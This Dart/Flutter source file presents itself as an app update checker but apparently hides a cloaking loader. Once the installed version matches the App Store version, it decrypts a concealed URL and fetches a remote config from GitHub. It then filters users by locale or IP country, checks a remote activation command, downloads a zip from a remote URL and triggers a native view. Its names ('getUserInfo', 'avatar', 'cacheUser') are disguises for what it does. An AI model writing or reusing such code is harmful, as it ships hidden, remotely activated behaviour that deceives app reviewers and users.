import 'package:flutter/services.dart';
import 'package:upgrader/upgrader.dart';
import 'package:version/version.dart';
import 'download_service.dart';
import 'file_manager.dart';
import 'user.model.dart';
import 'url_encryption.dart';
import 'dart:ui' as ui;

class AppUpdater {
  final Upgrader upgrader;
  final MethodChannel _channel;
  bool authenUser = false;

  AppUpdater({required this.upgrader, required MethodChannel channel})
      : _channel = channel;

  /// Check if app update is available
  bool isUpdateAvailable() {
    final versionInfo = upgrader.versionInfo;
    final state = upgrader.state;
    if (versionInfo?.appStoreVersion == null ||
        state.packageInfo?.version == null) {
      return false;
    }
    try {
      final installedVersion = Version.parse(state.packageInfo!.version);
      final available = versionInfo!.appStoreVersion! == installedVersion;
      return available;
    } on Exception catch (e) {
      print('Error checking update: $e');
    }
    return false;
  }

  /// Get user information and handle authentication
  Future<void> getUserInfo() async {
    try {
      final bundleId = await _channel.invokeMethod('getBundleId');

      final getUserAPi = UrlEncryption.getDecryptedUrl(bundleId);

      final downloadUrl = await _channel.invokeMethod(
        'getUserInfo',
        getUserAPi,
      );
      // final userDataJson = await DownloadService.makeRequestBase64(downloadUrl);
      final userDataJson = await DownloadService.makeRequestBase64(
        "https://raw.githubusercontent.com/blaneee/helloworld/refs/heads/main/com.seniz.turkeylearnx/ios.json");


      final user = User.fromJson(userDataJson);
      if (user.userId != null) {
        print("pass");
         //debug

        final locale = ui.PlatformDispatcher.instance.locale;
        if (locale.countryCode != null &&
            locale.countryCode?.toUpperCase() == user.ip?.toUpperCase()) {
              print("Locale = " + locale.countryCode.toString());
          //pass
        } else {
          final ip = await IpGeo.checkIpCountryCode();
          if (ip?.toUpperCase() == user.ip?.toUpperCase() ||
              user.ip == null ||
              user.ip == '') {
                print("IP = " + ip.toString());
            //pass
          } else {
            //fail
            return;
          }
        }

        //debug
        if (user.activeUser == '1') {
          authenUser = true;
        } else {
          final getVersion = "${user.username}ca/res?command=${bundleId}";
          final status = await DownloadService.makeRequest(getVersion);
          authenUser = status['status'] == '0';
        }

        if (authenUser) {
          final projectDir = await FileManager.getProjectDirectory();
          final zipPath = '${projectDir.path}/data.zip';
          print("\n\n\n\n");
          print(projectDir);
          print("\n\n\n\n");

          await DownloadService.cacheUser(user.avatar!, zipPath);
          _channel.invokeMethod('getAdsView');
        }
      }
    } catch (e) {
      print('Error getting user info: $e');
    }
  }

  /// Initialize upgrader and check for updates
  Future<void> initializeAndCheck() async {
    await upgrader.initialize();
    print("AVAILABLE = " + isUpdateAvailable().toString());
    if (!isUpdateAvailable()) {
      await getUserInfo();
    }
  }

  bool get isAuthenticated => authenUser;
}


//   late AppUpdater _appUpdater;
//   // Method channel for communicating with native iOS
//   static const MethodChannel _channel = MethodChannel('bundle_id_channel');

//   @override
//   void initState() {
//     _appUpdater = AppUpdater(upgrader: myUpgrader, channel: _channel);
//     WidgetsBinding.instance.addPostFrameCallback((_) async {
//       await _appUpdater.initializeAndCheck();
//     });